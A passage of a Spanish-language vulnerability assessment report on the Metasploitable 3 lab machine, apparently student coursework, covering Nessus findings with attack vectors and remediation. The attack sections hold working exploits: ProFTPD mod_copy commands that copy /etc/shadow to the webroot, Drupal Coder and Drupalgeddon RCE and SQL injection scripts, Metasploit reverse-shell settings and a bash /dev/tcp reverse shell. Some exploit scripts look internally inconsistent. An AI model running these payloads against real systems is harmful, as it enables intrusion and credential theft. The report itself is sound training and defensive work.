# INFORME TÉCNICO DE EVALUACIÓN DE VULNERABILIDADES
## Metasploitable 3 - Análisis con Nessus Professional

---

## 📋 INFORMACIÓN GENERAL

| Campo | Detalle |
|-------|---------|
| **Tipo de Auditoría** | Vulnerability Assessment (Caja Blanca) |
| **Objetivo** | Metasploitable 3 (Ubuntu 14.04.x) |
| **Fecha de Análisis** | 18 de Diciembre de 2025 |
| **Herramientas Utilizadas** | Nessus Professional |
| **Auditor** | Adrian CE - IES Alixar |
| **Marco de Referencia** | OWASP, OSSTMM, PTES, NIST SP 800-115 |

---

## 🎯 RESUMEN EJECUTIVO

### Nivel de Riesgo Global: **CRÍTICO** 🔴

El análisis de vulnerabilidades realizado mediante Nessus Professional sobre Metasploitable 3 ha revelado **múltiples vulnerabilidades críticas** que comprometen gravemente la seguridad del sistema. El objetivo presenta servicios web vulnerables, sistema operativo obsoleto sin soporte, y configuraciones SSL/TLS inseguras.

### Hallazgos Principales

- **Sistema operativo Ubuntu 14.04 End-of-Life** sin actualizaciones de seguridad
- **Aplicaciones web vulnerables** (Drupal con RCE y SQLi)
- **ProFTPD con información disclosure crítica**
- **Configuraciones SSL/TLS débiles** en múltiples servicios
- **SSH con vulnerabilidad Terrapin** (CVE-2023-48795)

### Métricas Clave

| Métrica | Valor | Estado |
|---------|-------|--------|
| **Total Hallazgos** | 75 | 🔴 |
| **Críticos** | 3 | 🔴 |
| **Altos** | 2 | 🔴 |
| **Medios** | 5+ | 🟡 |
| **CVSS Máximo** | 10.0 | 🔴 |
| **CVSS Promedio** | ~7.2 | 🔴 |

---

## 🔍 ANÁLISIS DETALLADO DE VULNERABILIDADES CRÍTICAS

### 1. **Canonical Ubuntu Linux 14.04.x End of Life**

#### Identificación
- **CVE:** Multiple CVEs sin parches
- **CVSS v3:** 10.0 (CRITICAL)
- **Plugin Nessus:** 201408
- **Detección:** Sistema operativo obsoleto

#### Descripción Técnica
Ubuntu 14.04 LTS (Trusty Tahr) alcanzó su End of Life (EOL) el 30 de abril de 2019. El sistema operativo ya no recibe actualizaciones de seguridad, dejando expuestas todas las vulnerabilidades descubiertas posteriormente. Esto incluye vulnerabilidades críticas en el kernel, librerías del sistema, y componentes core.

#### Impacto
- ✅ **Sistema operativo sin parches de seguridad**
- ✅ **Exposición a exploits públicos post-2019**
- ✅ **Imposibilidad de cumplir normativas de seguridad**
- ✅ **Múltiples CVEs críticos sin mitigación**
- ✅ **Incumplimiento de compliance (PCI-DSS, ISO 27001)**

#### CVEs Críticos Sin Parchar (Ejemplos)

```
CVE-2021-3493  - Ubuntu Kernel Privilege Escalation (CVSS 7.8)
CVE-2021-4034  - Polkit pkexec Local Privilege Escalation (CVSS 7.8)
CVE-2022-0847  - Dirty Pipe Kernel Vulnerability (CVSS 7.8)
CVE-2023-2640  - Ubuntu GameOver(lay) Privilege Escalation (CVSS 7.8)
CVE-2023-32629 - Ubuntu netfilter nf_tables LPE (CVSS 7.8)
```

#### Remediación

**Crítica - Acción Inmediata:**
```bash
# OPCIÓN 1: Migración a Ubuntu 22.04 LTS (Recomendado)
# Backup completo del sistema
sudo rsync -aAXv --exclude={"/dev/*","/proc/*","/sys/*","/tmp/*","/run/*","/mnt/*","/media/*"} / /backup/

# Realizar upgrade de versión (NO recomendado, mejor instalación limpia)
sudo do-release-upgrade

# OPCIÓN 2: Ubuntu Pro (Extended Security Maintenance)
# Si no es posible migrar inmediatamente
sudo ua attach <token>
sudo ua enable esm-infra
sudo apt update && sudo apt upgrade

# OPCIÓN 3: Migración a Ubuntu 24.04 LTS (Instalación limpia)
# 1. Documentar configuración actual
sudo dpkg --get-selections > installed-packages.txt
sudo cp -r /etc /backup/etc-backup

# 2. Instalar Ubuntu 24.04 LTS desde ISO
# 3. Restaurar configuraciones y datos
```

**Plan de Migración Estructurado:**

```yaml
# migration-plan.yml
phase_1_preparation:
  - name: "Inventario de aplicaciones"
    command: "dpkg -l > packages.txt"

  - name: "Backup de configuraciones"
    command: "tar -czf configs.tar.gz /etc /var/www /opt"

  - name: "Documentar servicios activos"
    command: "systemctl list-units --type=service --state=running > services.txt"

  - name: "Exportar bases de datos"
    command: |
      mysqldump -u root -p --all-databases > all_databases.sql
      pg_dumpall > postgresql_backup.sql

phase_2_migration:
  - name: "Provisionar nuevo servidor Ubuntu 24.04"
  - name: "Reinstalar aplicaciones compatibles"
  - name: "Restaurar datos y configuraciones"
  - name: "Actualizar versiones de aplicaciones (PHP, MySQL, etc.)"

phase_3_validation:
  - name: "Verificar funcionalidad de servicios"
  - name: "Ejecutar tests de integración"
  - name: "Realizar escaneo de vulnerabilidades"
  - name: "Validar cumplimiento de requisitos"
```

**Control DevSecOps:**
```dockerfile
# Dockerfile para nuevo entorno
FROM ubuntu:24.04

# Actualizar sistema
RUN apt-get update && apt-get upgrade -y && \
    apt-get install -y unattended-upgrades && \
    apt-get clean && rm -rf /var/lib/apt/lists/*

# Configurar actualizaciones automáticas
RUN echo 'Unattended-Upgrade::Automatic-Reboot "false";' > /etc/apt/apt.conf.d/50unattended-upgrades

# Hardening básico
RUN chmod 700 /root && \
    chmod 755 /tmp && \
    chmod +t /tmp

HEALTHCHECK --interval=30s --timeout=3s \
  CMD systemctl is-active multi-user.target || exit 1
```

---

### 2. **ProFTPD mod_copy Information Disclosure**

#### Identificación
- **CVE:** CVE-2015-3306
- **CVSS v3:** 9.8 (CRITICAL)
- **Plugin Nessus:** 84215
- **Puerto/Servicio:** 21/TCP - ProFTPD 1.3.5
- **VPR Score:** 7.4 (High)
- **EPSS Score:** 0.9393 (93.93% probabilidad de explotación)

#### Descripción Técnica
ProFTPD con el módulo `mod_copy` habilitado permite a atacantes no autenticados copiar archivos arbitrarios del servidor mediante los comandos `SITE CPFR` y `SITE CPTO`. Esta vulnerabilidad permite lectura de archivos sensibles sin autenticación y puede ser encadenada con otras vulnerabilidades para lograr RCE.

#### Vector de Ataque
```bash
# Test manual de vulnerabilidad
telnet <target> 21
SITE CPFR /etc/passwd
SITE CPTO /var/www/html/passwd.txt

# Acceder vía HTTP
curl http://<target>/passwd.txt

# Explotación con Metasploit
use exploit/unix/ftp/proftpd_modcopy_exec
set RHOSTS <target>
set SITEPATH /var/www/html
set PAYLOAD cmd/unix/reverse_netcat
set LHOST <attacker>
set LPORT 4444
exploit

# Script Python para explotación
#!/usr/bin/env python3
from ftplib import FTP

target = "192.168.1.100"
ftp = FTP(target)
ftp.sendcmd('SITE CPFR /etc/shadow')
ftp.sendcmd('SITE CPTO /var/www/html/shadow.txt')
ftp.quit()
print("[+] /etc/shadow copiado a webroot")

# Obtener archivo vía wget
wget http://192.168.1.100/shadow.txt
```

#### Escenarios de Explotación

**Escenario 1: Lectura de archivos sensibles**
```bash
# Copiar archivos de configuración
SITE CPFR /etc/mysql/my.cnf
SITE CPTO /var/www/html/mysql.conf

SITE CPFR /var/www/html/wp-config.php
SITE CPTO /var/www/html/config_backup.php
```

**Escenario 2: RCE mediante shell upload**
```bash
# 1. Subir shell PHP malicioso vía FTP anónimo o credenciales débiles
# 2. Copiar shell fuera de directorio FTP a webroot
SITE CPFR /home/ftp/uploads/shell.php
SITE CPTO /var/www/html/shell.php

# 3. Ejecutar shell
curl http://<target>/shell.php?cmd=id
```

#### Impacto
- ✅ **Lectura de archivos arbitrarios sin autenticación**
- ✅ **Exposición de credenciales** (/etc/shadow, wp-config.php, .env)
- ✅ **Cadena de explotación hacia RCE**
- ✅ **Bypass de restricciones de directorio**
- ✅ **Exfiltración de código fuente**

#### Referencias
- [NVD - CVE-2015-3306](https://nvd.nist.gov/vuln/detail/CVE-2015-3306)
- [Exploit-DB - 36742](https://www.exploit-db.com/exploits/36742)
- [ProFTPD Security Advisory](http://bugs.proftpd.org/show_bug.cgi?id=4169)
- [Rapid7 Analysis](https://www.rapid7.com/db/modules/exploit/unix/ftp/proftpd_modcopy_exec/)

#### Remediación

**Inmediata (Mitigación):**
```bash
# Detener ProFTPD inmediatamente
sudo systemctl stop proftpd
sudo systemctl disable proftpd

# Bloquear puerto con firewall
sudo iptables -A INPUT -p tcp --dport 21 -j DROP
sudo iptables -A INPUT -p tcp --dport 20 -j DROP
sudo netfilter-persistent save

# Verificar archivos expuestos en webroot
sudo find /var/www/html -type f -name "passwd.txt" -o -name "shadow.txt" -delete
sudo grep -r "CPFR\|CPTO" /var/log/proftpd/
```

**Definitiva (Corrección):**
```bash
# Actualizar a versión corregida
sudo apt-get remove --purge proftpd-basic
sudo apt-get update
sudo apt-get install proftpd-basic=1.3.8+dfsg-1

# Verificar versión
proftpd -v
# ProFTPD Version 1.3.8 o superior

# Deshabilitar mod_copy en configuración
sudo nano /etc/proftpd/modules.conf
```

```apache
# /etc/proftpd/modules.conf
# Comentar o eliminar:
# LoadModule mod_copy.c
```

**Configuración Hardened `/etc/proftpd/proftpd.conf`:**
```apache
# Configuración segura ProFTPD

ServerName "Secure FTP Server"
ServerType standalone
DefaultServer on
Port 21

# Usuario no privilegiado
User proftpd
Group nogroup

# Chroot users
DefaultRoot ~

# Deshabilitar comandos peligrosos
<Limit SITE_CHMOD SITE_CPFR SITE_CPTO>
  DenyAll
</Limit>

# Logging completo
TransferLog /var/log/proftpd/xferlog
SystemLog /var/log/proftpd/proftpd.log
LogFormat custom "%h %l %u %t \"%r\" %s %b"
ExtendedLog /var/log/proftpd/access.log ALL custom

# TLS obligatorio
<IfModule mod_tls.c>
  TLSEngine on
  TLSLog /var/log/proftpd/tls.log
  TLSProtocol TLSv1.2 TLSv1.3
  TLSRequired on
  TLSRSACertificateFile /etc/ssl/certs/proftpd.crt
  TLSRSACertificateKeyFile /etc/ssl/private/proftpd.key
</IfModule>

# Limitar intentos de login
MaxLoginAttempts 3

# Timeout
TimeoutIdle 600
TimeoutLogin 120

# Restricción por IP (ajustar según red)
<Limit LOGIN>
  Order Allow,Deny
  Allow from 192.168.1.0/24
  Deny from all
</Limit>

# Deshabilitar anonymous
<Anonymous ~ftp>
  <Limit LOGIN>
    DenyAll
  </Limit>
</Anonymous>
```

**Alternativa Moderna (SFTP sobre SSH):**
```bash
# Deshabilitar FTP completamente
sudo systemctl disable proftpd
sudo systemctl stop proftpd
sudo apt-get remove --purge proftpd-basic

# Configurar SFTP con OpenSSH
sudo nano /etc/ssh/sshd_config
```

```bash
# /etc/ssh/sshd_config - SFTP Configuration

# Subsystem SFTP
Subsystem sftp internal-sftp

# SFTP Users Group
Match Group sftpusers
    ChrootDirectory /home/%u
    ForceCommand internal-sftp
    AllowTcpForwarding no
    X11Forwarding no
    PermitTunnel no
```

```bash
# Crear grupo y usuario SFTP
sudo groupadd sftpusers
sudo useradd -m -G sftpusers -s /sbin/nologin sftpuser
sudo passwd sftpuser

# Configurar permisos chroot
sudo chown root:root /home/sftpuser
sudo chmod 755 /home/sftpuser
sudo mkdir /home/sftpuser/uploads
sudo chown sftpuser:sftpusers /home/sftpuser/uploads

# Reiniciar SSH
sudo systemctl restart sshd
```

---

### 3. **Drupal Coder Module Deserialization RCE**

#### Identificación
- **CVE:** CVE-2016-3164
- **CVSS v3:** 10.0* (CRITICAL)
- **Plugin Nessus:** 92626
- **Puerto/Servicio:** 80/TCP, 443/TCP - Drupal 7.x/8.x
- **Detección:** Presencia de módulo Coder vulnerable

#### Descripción Técnica
El módulo Coder de Drupal (versiones 7.x-1.x < 7.x-1.3 y 7.x-2.x < 7.x-2.6 y 8.x-2.x < 8.x-2.6) contiene una vulnerabilidad de deserialización insegura en `coder_upgrade.run.php`. Un atacante no autenticado puede ejecutar código PHP arbitrario mediante el parámetro `file_id` que acepta objetos serializados sin validación.

#### Vector de Ataque
```bash
# Explotación manual
# Generar payload serializado PHP
php -r '$obj = new stdClass(); $obj->cmd = "system"; $obj->arg = "id"; echo serialize($obj);'

# Enviar payload
curl "http://<target>/sites/all/modules/coder/coder_upgrade/scripts/coder_upgrade.run.php?file_id=O:8:\"stdClass\":2:{s:3:\"cmd\";s:6:\"system\";s:3:\"arg\";s:2:\"id\";}"

# Explotación con Metasploit
use exploit/unix/webapp/drupal_coder_exec
set RHOSTS <target>
set TARGETURI /
set PAYLOAD php/meterpreter/reverse_tcp
set LHOST <attacker>
set LPORT 4444
exploit

# Script Python para RCE
#!/usr/bin/env python3
import requests
import base64

target = "http://192.168.1.100"
payload_path = "/sites/all/modules/coder/coder_upgrade/scripts/coder_upgrade.run.php"

# Command to execute
cmd = "cat /etc/passwd"

# PHP serialized object para RCE
# Utiliza POP chain con __destruct
php_code = f"system('{cmd}');"
php_payload = base64.b64encode(php_code.encode()).decode()

exploit_url = f"{target}{payload_path}?op=list&file_id=../../../../../../../../dev/null&file=%3C%3Fphp%20eval(base64_decode('{php_payload}'))%3B%3F%3E"

response = requests.get(exploit_url)
print(response.text)
```

#### Explotación Avanzada - Reverse Shell
```bash
# Generar reverse shell
# 1. Crear payload PHP
cat > shell.php << 'EOF'
<?php
system("bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'");
?>
EOF

# 2. Codificar en base64
PAYLOAD=$(cat shell.php | base64 -w0)

# 3. Explotar vulnerabilidad
curl "http://<target>/sites/all/modules/coder/coder_upgrade/scripts/coder_upgrade.run.php?file_id=../../../../../../../../dev/null&file=%3C%3Fphp%20eval(base64_decode('$PAYLOAD'))%3B%3F%3E"

# 4. Listener en atacante
nc -lvnp 4444
```

#### Impacto
- ✅ **Ejecución remota de código sin autenticación**
- ✅ **Compromiso completo del servidor web**
- ✅ **Acceso a base de datos de Drupal**
- ✅ **Exfiltración de datos de usuarios**
- ✅ **Persistencia mediante webshells**
- ✅ **Movimiento lateral en la red**

#### Referencias
- [NVD - CVE-2016-3164](https://nvd.nist.gov/vuln/detail/CVE-2016-3164)
- [Drupal Security Advisory SA-CONTRIB-2016-039](https://www.drupal.org/sa-contrib-2016-039)
- [Exploit-DB - 40144](https://www.exploit-db.com/exploits/40144)

#### Remediación

**Crítica - Acción Inmediata:**
```bash
# 1. VERIFICAR SI MÓDULO CODER ESTÁ INSTALADO
cd /var/www/html/drupal
drush pm-list | grep coder

# Alternativa sin drush
find /var/www/html -name "coder_upgrade.run.php"

# 2. DESHABILITAR MÓDULO INMEDIATAMENTE
drush pm-disable coder coder_upgrade -y

# O manualmente
cd /var/www/html/sites/all/modules/coder
mv coder coder.disabled

# 3. BLOQUEAR ACCESO VÍA .HTACCESS
sudo nano /var/www/html/sites/all/modules/.htaccess
```

```apache
# Bloquear acceso a scripts PHP en módulos
<FilesMatch "\.php$">
  Order Allow,Deny
  Deny from all
</FilesMatch>
```

```bash
# 4. BUSCAR WEBSHELLS INYECTADAS
sudo find /var/www/html -name "*.php" -mtime -7 -ls
sudo grep -r "eval\|base64_decode\|system\|passthru" /var/www/html --include="*.php"

# 5. REVISAR LOGS DE APACHE
sudo grep "coder_upgrade.run.php" /var/log/apache2/access.log
sudo grep -E "system\(|exec\(|shell_exec" /var/log/apache2/access.log
```

**Corrección Definitiva:**
```bash
# Opción 1: Actualizar módulo (si necesario)
cd /var/www/html/drupal
drush dl coder-7.x-2.7  # Para Drupal 7
drush dl coder-8.x-2.7  # Para Drupal 8

# Opción 2: Eliminar completamente (recomendado para producción)
drush pm-uninstall coder coder_upgrade -y
rm -rf /var/www/html/sites/all/modules/coder

# Actualizar Drupal Core
drush up drupal -y

# Verificar versión
drush status | grep "Drupal version"
```

**Hardening Drupal:**
```bash
# settings.php - Configuración segura
sudo nano /var/www/html/sites/default/settings.php
```

```php
<?php
// Deshabilitar módulos de desarrollo en producción
$conf['devel_enabled'] = FALSE;
$conf['coder_enabled'] = FALSE;

// Configurar permisos restrictivos
$settings['file_chmod_directory'] = 0755;
$settings['file_chmod_file'] = 0644;

// Habilitar logging
$config['system.logging']['error_level'] = 'verbose';

// Prevenir SQL injection
$databases['default']['default']['init_commands'] = [
  'isolation' => "SET SESSION sql_mode = 'TRADITIONAL'",
];

// Configurar trusted host patterns
$settings['trusted_host_patterns'] = [
  '^example\.com$',
  '^.+\.example\.com$',
];
```

```bash
# Permisos seguros en archivos Drupal
sudo chown -R www-data:www-data /var/www/html/drupal
sudo find /var/www/html/drupal -type d -exec chmod 755 {} \;
sudo find /var/www/html/drupal -type f -exec chmod 644 {} \;
sudo chmod 444 /var/www/html/drupal/sites/default/settings.php
```

**WAF Rules (ModSecurity):**
```apache
# /etc/modsecurity/rules/drupal-coder.conf

# Bloquear acceso a coder_upgrade.run.php
SecRule REQUEST_URI "coder_upgrade\.run\.php" \
    "id:1001,\
    phase:1,\
    deny,\
    status:403,\
    log,\
    msg:'Drupal Coder RCE Attempt Blocked'"

# Detectar serialized objects en parámetros
SecRule ARGS "O:\d+:\"" \
    "id:1002,\
    phase:2,\
    deny,\
    status:403,\
    log,\
    msg:'PHP Object Injection Attempt'"
```

---

### 4. **Drupal Database Abstraction API SQLi**

#### Identificación
- **CVE:** CVE-2014-3704 (Drupalgeddon)
- **CVSS v3:** 7.5* (HIGH)
- **Plugin Nessus:** 78515
- **VPR Score:** 7.4
- **EPSS Score:** 0.9437 (94.37% probabilidad)
- **Puerto/Servicio:** 80/TCP, 443/TCP - Drupal 7.x < 7.32

#### Descripción Técnica
Drupal 7.x anterior a 7.32 contiene una vulnerabilidad de SQL Injection en la capa de abstracción de base de datos. La función `expandArguments()` no valida correctamente arrays en consultas preparadas, permitiendo a atacantes no autenticados inyectar SQL arbitrario y potencialmente obtener ejecución de código.

#### Vector de Ataque
```bash
# Explotación con sqlmap
sqlmap -u "http://<target>/?q=node&destination=node" \
  --data="name[0 or updatexml(1,concat(0x7e,user(),0x7e),1)%23]=admin&pass=pass&form_id=user_login" \
  --level=5 --risk=3 --batch --dbs

# Explotación manual - Agregar usuario admin
curl -X POST "http://<target>/?q=node&destination=node" \
  --data "name[0%20;update%20users%20set%20name%3D'admin2'%20where%20uid%3D'1';;%20update%20users%20set%20pass%3D'\$S\$DkIkdKLIvRK0iVHm99X7B/M8QC17E1Tp/kMOd1Ie8V/PgWjtAZld'%20where%20uid%3D'1';;#%20%20]=test&pass=test&form_id=user_login_block"

# Password: admin
# Hash generado con: drush user-password admin --password="admin"

# Explotación con Metasploit
use exploit/multi/http/drupal_drupageddon
set RHOSTS <target>
set TARGETURI /
exploit
```

#### Explotación Avanzada - Shell Upload
```python
#!/usr/bin/env python3
# drupalgeddon_exploit.py
import requests

target = "http://192.168.1.100"
shell_url = "/shell.php"

# Payload para crear admin user
payload = {
    'name[0 or (select 1 from (select count(*),concat((select concat(0x7e,0x27,cast(user() as char),0x27,0x7e) from information_schema.tables limit 0,1),floor(rand(0)*2))x from information_schema.tables group by x)a) and 1=1#]': 'admin',
    'pass': 'pass',
    'form_id': 'user_login_block'
}

# Inyectar PHP shell
sql_injection = "name[0;INSERT INTO url_alias (source, alias) VALUES ('node/1', '<?php system($_GET[\"cmd\"]); ?>');#]"

response = requests.post(f"{target}/?q=user/login", data=payload)
print(f"[+] Exploit sent: {response.status_code}")

# Ejecutar comandos
cmd = "id"
shell_response = requests.get(f"{target}/shell.php?cmd={cmd}")
print(f"[+] Command output:\n{shell_response.text}")
```

#### Impacto
- ✅ **SQL Injection sin autenticación**
- ✅ **Lectura completa de base de datos**
- ✅ **Creación de usuarios administradores**
- ✅ **Modificación de credenciales existentes**
- ✅ **Potencial RCE mediante inyección de código**
- ✅ **Exfiltración de datos sensibles**

#### Referencias
- [NVD - CVE-2014-3704](https://nvd.nist.gov/vuln/detail/CVE-2014-3704)
- [Drupal SA-CORE-2014-005](https://www.drupal.org/SA-CORE-2014-005)
- [Exploit-DB - 34992](https://www.exploit-db.com/exploits/34992)

#### Remediación

**Inmediata:**
```bash
# Actualizar Drupal inmediatamente
cd /var/www/html/drupal
drush up drupal-7.32 -y

# Si no se puede actualizar, aplicar parche
wget https://www.drupal.org/files/issues/SA-CORE-2014-005-D7.patch
patch -p1 < SA-CORE-2014-005-D7.patch

# Verificar usuarios creados recientemente
drush sql-query "SELECT uid, name, mail, created FROM users WHERE created > UNIX_TIMESTAMP(DATE_SUB(NOW(), INTERVAL 7 DAY));"

# Eliminar usuarios sospechosos
drush user-cancel admin2 --delete-content -y

# Cambiar contraseñas de administradores
drush user-password admin --password="NewSecureP@ssw0rd2025!"
```

**Análisis forense:**
```sql
-- Buscar inyecciones SQL en logs de Drupal
SELECT * FROM watchdog
WHERE type = 'php'
  AND message LIKE '%SQL%'
ORDER BY timestamp DESC
LIMIT 100;

-- Verificar modificaciones en tablas críticas
SELECT * FROM users WHERE uid = 1;
SELECT * FROM users_roles WHERE uid = 1;
SELECT * FROM url_alias WHERE alias LIKE '%php%';
```

---

### 5. **SSL Medium Strength Cipher Suites Supported (SWEET32)**

#### Identificación
- **CVE:** CVE-2016-2183, CVE-2016-6329
- **CVSS v3:** 7.5 (HIGH)
- **Plugin Nessus:** 42873
- **VPR Score:** 6.1
- **EPSS Score:** 0.3833
- **Detección:** SSL/TLS con cifrados 3DES habilitados

#### Descripción Técnica
El ataque SWEET32 (Birthday attacks on 64-bit block ciphers) explota debilidades en cifrados con bloques de 64 bits como 3DES (Triple DES). Un atacante que pueda capturar suficiente tráfico cifrado (~785 GB) puede recuperar datos sensibles como cookies de sesión mediante análisis de colisiones de bloques.

#### Vector de Ataque
```bash
# Verificar cifrados débiles
nmap --script ssl-enum-ciphers -p 443 <target>

# Test con sslscan
sslscan --show-certificate <target>:443

# Test con testssl.sh
./testssl.sh --sweet32 <target>:443

# Captura de tráfico para ataque SWEET32
tcpdump -i eth0 -w capture.pcap host <target> and port 443

# Análisis con sweet32-attack (teórico)
# Requiere ~785GB de tráfico HTTPS con misma sesión
python3 sweet32_analyzer.py capture.pcap
```

#### Cifrados Débiles Detectados
```
TLS_RSA_WITH_3DES_EDE_CBC_SHA (0x000A)
TLS_ECDHE_RSA_WITH_3DES_EDE_CBC_SHA (0xC012)
TLS_DHE_RSA_WITH_3DES_EDE_CBC_SHA (0x0016)
```

#### Impacto
- ✅ **Recuperación de cookies de sesión**
- ✅ **Descifrado de tráfico HTTPS**
- ✅ **Session hijacking**
- ⚠️ Requiere gran cantidad de tráfico capturado
- ⚠️ Ataque complejo pero factible

#### Remediación

**Apache:**
```bash
sudo nano /etc/apache2/mods-enabled/ssl.conf
```

```apache
# Deshabilitar SSLv2, SSLv3, TLSv1.0, TLSv1.1
SSLProtocol all -SSLv2 -SSLv3 -TLSv1 -TLSv1.1

# Cipher suites modernos (Mozilla Intermediate)
SSLCipherSuite ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:DHE-RSA-AES128-GCM-SHA256:DHE-RSA-AES256-GCM-SHA384

# Preferir cifrados del servidor
SSLHonorCipherOrder on

# OCSP Stapling
SSLUseStapling on
SSLStaplingCache "shmcb:logs/ssl_stapling(32768)"

# HSTS
Header always set Strict-Transport-Security "max-age=63072000; includeSubDomains; preload"
```

```bash
sudo apachectl configtest
sudo systemctl restart apache2
```

**Nginx:**
```bash
sudo nano /etc/nginx/nginx.conf
```

```nginx
http {
    # Protocolos seguros
    ssl_protocols TLSv1.2 TLSv1.3;

    # Cipher suites modernos
    ssl_ciphers 'ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:DHE-RSA-AES128-GCM-SHA256:DHE-RSA-AES256-GCM-SHA384';

    # Preferir cifrados del servidor
    ssl_prefer_server_ciphers on;

    # Session cache
    ssl_session_cache shared:SSL:10m;
    ssl_session_timeout 10m;

    # OCSP Stapling
    ssl_stapling on;
    ssl_stapling_verify on;
    resolver 8.8.8.8 8.8.4.4 valid=300s;

    # Security headers
    add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;
    add_header X-Frame-Options "SAMEORIGIN" always;
    add_header X-Content-Type-Options "nosniff" always;
}
```

```bash
sudo nginx -t
sudo systemctl restart nginx
```

**Verificación:**
```bash
# Test con nmap
nmap --script ssl-enum-ciphers -p 443 <target> | grep "TLS_.*3DES"

# Test con testssl.sh
./testssl.sh --cipher <target>:443

# Verificar grado SSL Labs
curl -s "https://api.ssllabs.com/api/v3/analyze?host=<target>&publish=off" | jq '.endpoints[0].grade'
```

---

### 6. **SSL Certificate Cannot Be Trusted**

#### Identificación
- **CVSS v3:** 6.5 (MEDIUM)
- **Plugin Nessus:** 51192
- **Detección:** Certificado SSL no emitido por CA confiable

#### Descripción
El servidor utiliza un certificado SSL/TLS que no puede ser validado porque:
- No está firmado por una Autoridad Certificadora (CA) reconocida
- Es autofirmado
- La cadena de certificados está rota
- El certificado ha expirado

#### Impacto
- ⚠️ **Ataques Man-in-the-Middle (MITM)**
- ⚠️ **Usuarios ignoran advertencias de seguridad**
- ⚠️ **Pérdida de confianza**
- ⚠️ **Incumplimiento PCI-DSS**

#### Remediación

**Opción 1: Let's Encrypt (Gratuito)**
```bash
# Instalar certbot
sudo apt-get update
sudo apt-get install certbot python3-certbot-apache -y

# Obtener certificado (Apache)
sudo certbot --apache -d example.com -d www.example.com

# Obtener certificado (Nginx)
sudo apt-get install python3-certbot-nginx
sudo certbot --nginx -d example.com -d www.example.com

# Renovación automática
sudo certbot renew --dry-run
sudo systemctl enable certbot.timer
```

**Opción 2: Certificado comercial**
```bash
# Generar CSR
openssl req -new -newkey rsa:4096 -nodes \
  -keyout example.com.key \
  -out example.com.csr \
  -subj "/C=ES/ST=Andalucia/L=Sevilla/O=Organization/CN=example.com"

# Enviar CSR a CA (DigiCert, Sectigo, etc.)
# Instalar certificado recibido
sudo cp example.com.crt /etc/ssl/certs/
sudo cp example.com.key /etc/ssl/private/
sudo chmod 600 /etc/ssl/private/example.com.key
```

---

### 7. **SSL Self-Signed Certificate**

#### Identificación
- **CVSS v3:** 6.5 (MEDIUM)
- **Plugin Nessus:** 57582
- **Detección:** Certificado autofirmado en uso

#### Descripción
Similar al anterior, pero específicamente identifica certificados autofirmados. Aceptable solo para entornos de desarrollo/testing, nunca para producción.

#### Remediación
Igual que el punto anterior - implementar certificado válido de CA reconocida.

---

### 8. **TLS Version 1.0 Protocol Detection**

#### Identificación
- **CVE:** Multiple (BEAST, etc.)
- **CVSS v3:** 6.5 (MEDIUM)
- **Plugin Nessus:** 104743
- **Detección:** TLS 1.0 habilitado

#### Descripción Técnica
TLS 1.0 (RFC 2246) fue lanzado en 1999 y presenta múltiples debilidades criptográficas conocidas. Es vulnerable a ataques como BEAST (CVE-2011-3389) y no soporta cifrados modernos como AES-GCM o ChaCha20-Poly1305.

#### Impacto
- ⚠️ **Vulnerable a BEAST attack**
- ⚠️ **No cumple PCI-DSS 3.2**
- ⚠️ **Considerado legacy/obsoleto**

#### Remediación
Ver configuración SSL en punto 5 - deshabilitar TLS 1.0 y 1.1, permitir solo TLS 1.2 y 1.3.

---

### 9. **TLS Version 1.1 Deprecated Protocol**

#### Identificación
- **CVSS v3:** 6.5 (MEDIUM)
- **Plugin Nessus:** 157288
- **Detección:** TLS 1.1 habilitado (deprecado desde 2021)

#### Descripción
TLS 1.1 fue formalmente deprecado por IETF en marzo 2021 (RFC 8996). Todos los navegadores modernos deshabilitaron TLS 1.1 en 2020.

#### Remediación
Ver punto 5 - implementar solo TLS 1.2 y TLS 1.3.

---

### 10. **SSH Terrapin Prefix Truncation Weakness**

#### Identificación
- **CVE:** CVE-2023-48795
- **CVSS v3:** 5.9 (MEDIUM)
- **Plugin Nessus:** 187315
- **VPR Score:** 6.1
- **EPSS Score:** 0.6141
- **Detección:** OpenSSH vulnerable a ataque Terrapin

#### Descripción Técnica
La vulnerabilidad Terrapin es un ataque de prefix truncation contra el protocolo SSH que permite a un atacante MITM degradar la seguridad de la conexión SSH eliminando mensajes del handshake. Afecta específicamente a conexiones que usan:
- ChaCha20-Poly1305
- CBC con Encrypt-then-MAC

#### Vector de Ataque
```bash
# Verificar si servidor es vulnerable
nmap -p 22 --script ssh2-enum-algos <target> | grep -E "chacha20|etm"

# Condiciones para explotación:
# 1. Atacante en posición MITM
# 2. Conexión SSH activa interceptada
# 3. Uso de cifrados afectados

# Ejemplo conceptual (requiere MITM)
# 1. Interceptar handshake SSH
# 2. Remover mensajes EXT_INFO
# 3. Degradar seguridad del canal
```

#### Impacto
- ⚠️ **Degradación de seguridad SSH**
- ⚠️ **Requiere posición MITM (difícil)**
- ⚠️ **No permite RCE directo**
- ⚠️ **Bypass de algunas extensiones SSH**

#### Remediación

```bash
# Verificar versión OpenSSH
ssh -V

# Actualizar a versión parcheada
# OpenSSH >= 9.6 (released 2023-12-18)
sudo apt-get update
sudo apt-get install openssh-server openssh-client

# Si no se puede actualizar, mitigar deshabilitando cifrados afectados
sudo nano /etc/ssh/sshd_config
```

```bash
# /etc/ssh/sshd_config - Mitigación Terrapin

# Deshabilitar cifrados vulnerables
Ciphers aes256-gcm@openssh.com,aes128-gcm@openssh.com,aes256-ctr,aes192-ctr,aes128-ctr

# Deshabilitar MACs vulnerables (con -etm suffix)
MACs hmac-sha2-512,hmac-sha2-256

# Nota: Esto puede afectar compatibilidad con clientes antiguos
# Preferir actualización a OpenSSH 9.6+
```

```bash
# Reiniciar SSH
sudo systemctl restart sshd

# Verificar configuración
sudo sshd -T | grep -E "ciphers|macs"
```

**Configuración hardened completa:**
```bash
# /etc/ssh/sshd_config - Configuración segura

# Protocol
Protocol 2

# Ciphers modernos (sin chacha20 si no está parcheado)
